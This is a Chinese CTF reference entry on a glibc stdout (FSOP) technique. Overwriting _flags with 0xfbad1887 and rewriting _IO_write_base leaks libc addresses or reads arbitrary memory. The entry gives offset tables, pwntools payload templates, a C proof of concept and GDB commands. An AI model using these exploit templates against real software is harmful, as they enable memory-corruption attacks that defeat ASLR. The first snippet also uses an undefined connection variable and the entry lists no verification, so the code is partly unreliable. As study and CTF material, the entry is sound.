---
id: glibc-stdout-arbitrary-read-leak
title: "glibc stdout 泄露：0xfbad1800 与低字节改写 / 任意读"
category: 02-Pwn
subcategory: fsop
summary: "覆写 stdout 的 _flags 与写区间，借 _IO_do_write 把 libc 地址或任意内存回显出来。"
glibc_versions: [">=2.31", "<=2.38"]
arch: [amd64]
platform: [linux]
primitives: [partial-overwrite, stdout-overwrite]
provides: [libc-leak, arbitrary-read]
mitigations_bypass: [aslr, full-relro]
reliability: medium
verified_on: []
tags: [glibc-2.35, glibc-2.38, stdout, _IO_FILE_plus, "0xfbad1800", "0xfbad1887", _IO_write_base, libc-leak, arbitrary-read, fsop]
sources:
  - "D:/MyMarkdown/CTF-Resources/modern-pwn-docs/using.stdout.as.a.read.primitive/README.md"
  - "D:/MyMarkdown/CTF-Resources/modern-pwn-docs/using.stdout.as.a.read.primitive/simple.py"
  - "D:/MyMarkdown/CTF-Resources/ctf-wiki/docs/zh/docs/pwn/linux/user-mode/heap/ptmalloc2/tcache-attack.md"
  - "D:/MyMarkdown/CTF-Resources/ctf-wiki/docs/zh/docs/pwn/linux/user-mode/io-file/introduction.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

**版本与适用范围**

| 区间 | 状态 | 说明 |
|---|---|---|
| 2.31–2.34 | 可用 | 改 stdout 字段后由下一次输出/`fflush` 触发；需按目标补丁复核 |
| 2.35–2.38 | 可用 | modern-pwn-docs 的 2.38 文章给出了可复用的 `0xfbad1887` 模板 |
| 2.39+ | 未收录 | 本页来源只声明“libc 2.38 and lower”；必须按目标 libc 重新验证 |

**`_IO_FILE_plus` 相关字段（x86_64）**

| 偏移 | 字段 | 本技巧中的作用 |
|---:|---|---|
| 0x00 | `_flags` | 魔数 `0xfbad0000` + 状态位；必须清 `_IO_NO_WRITES`，置 `_IO_CURRENTLY_PUTTING`/`_IO_IS_APPENDING` |
| 0x08–0x18 | `_IO_read_ptr/end/base` | 清零，避免读区状态干扰输出判断 |
| 0x20 | `_IO_write_base` | 泄露区间起点；低字节清零可把起点向下舍入 |
| 0x28 | `_IO_write_ptr` | 泄露区间终点，保持/设为 `base + size` |
| 0x30 | `_IO_write_end` | 需配合写指针状态 |
| 0x38/0x40 | `_IO_buf_base/buf_end` | 任意读模板里给合法 buffer 边界 |
| 0x70 | `_fileno` | stdout 为 1；不要把其改成无效 fd |
| 0xd8 | vtable | 模板只在部分覆盖时保留原值，避免提前破坏 |

**关键状态位**

| 常量/位 | 值 | 写法的含义 |
|---|---:|---|
| `_IO_MAGIC` 高半字 | 0xfbad0000 | `_flags` 的魔数，写后仍保留 |
| `_IO_NO_WRITES` | 0x8 | 必须清除，否则 overflow 直接返回 EOF/报错 |
| `_IO_UNBUFFERED` | 0x2 | `0xfbad1887` 保留，`0xfbad1800` 清除；不同模板均可出现 |
| `_IO_CURRENTLY_PUTTING` | 0x800 | 必须置位以进入输出路径 |
| `_IO_IS_APPENDING` | 0x1000 | 置位后跳过 seek 逻辑，直接 flush |
| `_IO_USER_LOCK` | 0x8000 | 低 flags 处理的一部分，两种模板均未置位 |

- 单次触发链路：`printf/puts/fflush(stdout)` → `_IO_file_overflow(fp, EOF)` → `_IO_do_write(fp, fp->_IO_write_base, fp->_IO_write_ptr - fp->_IO_write_base)` → `write(1, ...)`。
- 低字节泄露：原始 `_IO_write_base` 指向 stdout 自身缓冲区附近时，将最低字节写成 0 会把起点向前挪（最多 0xff 字节）；`_IO_write_ptr` 保持不动，于是把下方内存一并写出。泄露长度 = `write_ptr - rounded_down_base`。
- 该技巧既需要能写 stdout 起始的 `_flags`/读指针，也需要能改写 `_IO_write_base`；只有“一个 NUL 越界到 write_base LSB”的题目通常还要先通过其他分配重叠到 stdout 起点设置 flags。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

1. **覆盖范围**：保留 `_fileno`、`_lock`、`_wide_data`、vtable 的原值。配置阶段只写 stdout 的 0x00~0x20/0x40，不要盲目写入 0xe0 字节，否则会把紧随其后的 libc 数据或锁字段一起覆盖。
2. **`_flags` 必须保留 `0xfbad` 高字并满足输出状态**：`0xfbad1800` 是常见最小写法；`0xfbad1887` 多保留低位 `LINKED|USER_BUF|UNBUFFERED|NO_READS`。二者都在公开样本中出现，核心是清除 `_IO_NO_WRITES` 并置 `CURRENTLY_PUTTING|IS_APPENDING`。
3. **`_IO_write_ptr > _IO_write_base`**：只有区间长度为正值才会发生 write；单字节泄露模板依赖原有 write_ptr，不要顺手清零它。
4. **低字节对齐不是必然变小**：若 `_IO_write_base` LSB 本来就是 0，清零不会移动起点；需要改两个低字节（例如向 0x100 边界舍入）或改成已知目标的低字节，并重新计算泄露长度。
5. **泄露位置来自精确布局**：不同 libc 的 stdout 与 `stderr`、缓冲区、锁对象相对位置不同；先从泄露中找 `0x7f...` 指针，再用目标 libc 的符号偏移反推。不要把示例中的“某个偏移处的指针”当作通用值。
6. **任意读模板**：将 `_IO_write_base=addr`、`_IO_write_ptr=addr+size`，并把 `write_end`、`buf_base`、`buf_end` 设为 `_IO_FILE_overflow` 能接受的范围（公开 2.38 模板见下），下一次 stdout 操作会把 `[addr, addr+size)` 写出。该模板不是“读内存到指针”，而是**将目标内存作为源**发往 fd=1。
7. **副作用显性化**：覆盖 stdout 后，普通菜单输出也会被重定向为泄露；如果程序用同一个 stdout 交互，应在泄露后避免继续依赖其正常格式，或读够后立刻转下一步。
8. **地址空间与指针**：`0xfbad1800` 只能修改低 flags；若目标 libc 在 2.35 之后对 `_IO_file_overflow` 增加状态校验，先 GDB 检查函数实际分支，再调整 flags（不要盲从模板）。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

**pwntools：低字节泄露（最常见入口）**

```python
from pwn import *

def leak_stdout_lsb(write, stdout_fp):
    # 0xfbad1887：保留低状态位；清空读区；最后 0x00 改 write_base 低字节
    payload = p64(0xfbad1887) + p64(0) * 3 + b"\x00"
    write(stdout_fp, payload)
    # 下一次 printf/puts/fflush(stdout) 之后，从连接读取泄露
    # 实际 recv 长度由原 write_ptr 与向下舍入后的 write_base 决定
    data = p.recv(0x100, timeout=1)
    return data
```

**pwntools：任意地址读模板（2.38 文章原样字段）**

```python
from pwn import *

def stdout_read(p, write, stdout_fp, addr, size):
    # +0x20 write_base=addr
    # +0x28 write_ptr=addr+size
    # +0x30 write_end=addr+size
    # +0x38 buf_base=addr+size
    # +0x40 buf_end=addr+size+1
    payload = (p64(0xfbad1887) + p64(0) * 3 +
               p64(addr) + p64(addr + size) * 3 + p64(addr + size + 1))
    write(stdout_fp, payload)
    # 需要程序发生一次 stdout 输出或 fflush(stdout) 才真正把区间写出
    return p.read(size)
```

**C：直接改写 FILE 字段以验证输出判断**

```c
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <string.h>

int main(void) {
    FILE *fp = stdout;
    setvbuf(stdout, NULL, _IONBF, 0);
    fp->_flags = 0xfbad1887;
    fp->_IO_read_ptr = fp->_IO_read_end = fp->_IO_read_base = NULL;
    fp->_IO_write_base = (char *)((uintptr_t)fp->_IO_write_base & ~0xffUL);
    fp->_IO_write_ptr = fp->_IO_write_base + 0x20; /* 示例区间；真实题按泄漏点 */
    fflush(fp);
    return 0;
}
```

**GDB 快速验证**

```gdb
set $fp = (char *)&_IO_2_1_stdout_
set *(unsigned int *)$fp = 0xfbad1887
set *(void **)($fp+0x08) = 0
set *(void **)($fp+0x10) = 0
set *(void **)($fp+0x18) = 0
p/x *(void **)($fp+0x20)
p/x *(void **)($fp+0x28)
# 观察下一处输出前后 [base, ptr) 的字节数
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 失败模式 | 症状 | 直接修法 |
|---|---|---|
| 没清 `_IO_read_ptr/_read_end/_read_base` | 输出仍走读模式/只输出固定错误，不泄露 | 先补齐 0x08/0x10/0x18 三个读指针，再改写区 |
| 覆盖到 `_lock`、`_mode` 或 vtable | 程序在输出前后 SIGSEGV 或报 invalid stdio handle | 限制覆盖长度；只写 stdout 前 0x48 字节；保留 0x70/0x88/0xd8 原值 |
| write_base 低字节已是 0 | 清零后泄露长度仍为 0 或地址偏移不变 | 改改更低两字节、将 write_base 整体置为目标区间起点，或用任意读模板 |
| 触发点不对 | 改完 FILE 没有任何输出 | 调 `fflush(stdout)`、`puts`、`printf` 或 main return 触发的 `_IO_flush_all_lockp`；不要用 `_exit` |
| 泄露基数算错 | 得到 0x7f 指针但 libc base 差一个量级 | 明确泄露在区间内的字节偏移，用精确 libc 计算 `value - symbol_st_value`；必要时连续采样两次确认 |
